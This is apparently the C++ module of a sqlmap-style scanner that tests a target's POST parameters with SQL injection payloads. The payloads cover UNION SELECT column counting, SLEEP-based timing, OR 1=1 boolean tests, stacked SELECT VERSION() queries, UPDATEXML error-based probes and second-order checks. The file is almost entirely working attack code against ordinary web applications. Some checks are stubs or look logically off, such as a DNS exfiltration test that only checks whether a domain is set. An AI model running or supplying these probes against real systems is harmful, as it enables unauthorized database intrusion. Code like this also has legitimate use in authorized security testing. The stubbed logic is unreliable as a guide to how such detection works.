#include "InjectTech.h"
#include "HttpRequest.h"
#include "Utils.h"
#include "Detection.h"
#include <chrono>

int InjectTech::DetectUnionColumnNum(const SqlmapConfig& cfg)
{
    for (int col = 1; col <= cfg.unionMaxColumn; col++)
    {
        std::string pay = "' UNION SELECT ";
        for (int i = 0;i < col;i++) pay += "1,";
        pay.pop_back();
        pay += "-- -";
        SqlmapConfig tempCfg = cfg;
        tempCfg.postData = pay;
        std::string resp = HttpRequest::SendRequest(tempCfg);
        if (!Detection::CheckInjectVuln(HttpRequest::SendRequest(cfg), resp, cfg))
            return col;
    }
    return 0;
}

bool InjectTech::DetectTimeInject(const SqlmapConfig& cfg)
{
    auto start = std::chrono::system_clock::now();
    SqlmapConfig tempCfg = cfg;
    tempCfg.postData = "' AND SLEEP(" + std::to_string(cfg.timeDelaySecond) + ")-- -";
    HttpRequest::SendRequest(tempCfg);
    auto end = std::chrono::system_clock::now();
    long long cost = std::chrono::duration_cast<std::chrono::seconds>(end - start).count();
    return cost >= cfg.timeDelaySecond - 1;
}

bool InjectTech::DetectBoolInject(const SqlmapConfig& cfg)
{
    SqlmapConfig cfg1 = cfg, cfg2 = cfg;
    cfg1.postData = "' OR 1=1-- -";
    cfg2.postData = "' AND 1=2-- -";
    std::string r1 = HttpRequest::SendRequest(cfg1);
    std::string r2 = HttpRequest::SendRequest(cfg2);
    return Detection::CheckInjectVuln(r2, r1, cfg);
}

bool InjectTech::DetectStackInject(const SqlmapConfig& cfg)
{
    SqlmapConfig tempCfg = cfg;
    tempCfg.postData = "';SELECT VERSION();-- -";
    std::string resp = HttpRequest::SendRequest(tempCfg);
    return resp.find("version") != std::string::npos;
}

bool InjectTech::DetectErrorInject(const SqlmapConfig& cfg)
{
    SqlmapConfig tempCfg = cfg;
    tempCfg.postData = "' AND UPDATEXML(1,VERSION(),1)-- -";
    std::string resp = HttpRequest::SendRequest(tempCfg);
    return resp.find("XPATH") != std::string::npos || resp.find("error") != std::string::npos;
}

bool InjectTech::DetectDnsExfilInject(const SqlmapConfig& cfg)
{
    if (cfg.dnsExfilDomain.empty()) return false;
    return true;
}

bool InjectTech::DetectSecondOrderInject(const SqlmapConfig& cfg)
{
    if (cfg.secondInjectUrl.empty()) return false;
    SqlmapConfig tempCfg = cfg;
    tempCfg.postData = "'testdata";
    HttpRequest::SendRequest(tempCfg);
    tempCfg.url = cfg.secondInjectUrl;
    std::string resp = HttpRequest::SendRequest(tempCfg);
    return resp.find("testdata") != std::string::npos;
}

void InjectTech::ParseTechFlag(SqlmapConfig& cfg)
{
    cfg.smartDetect = (cfg.techFlag.find('B') == std::string::npos);
}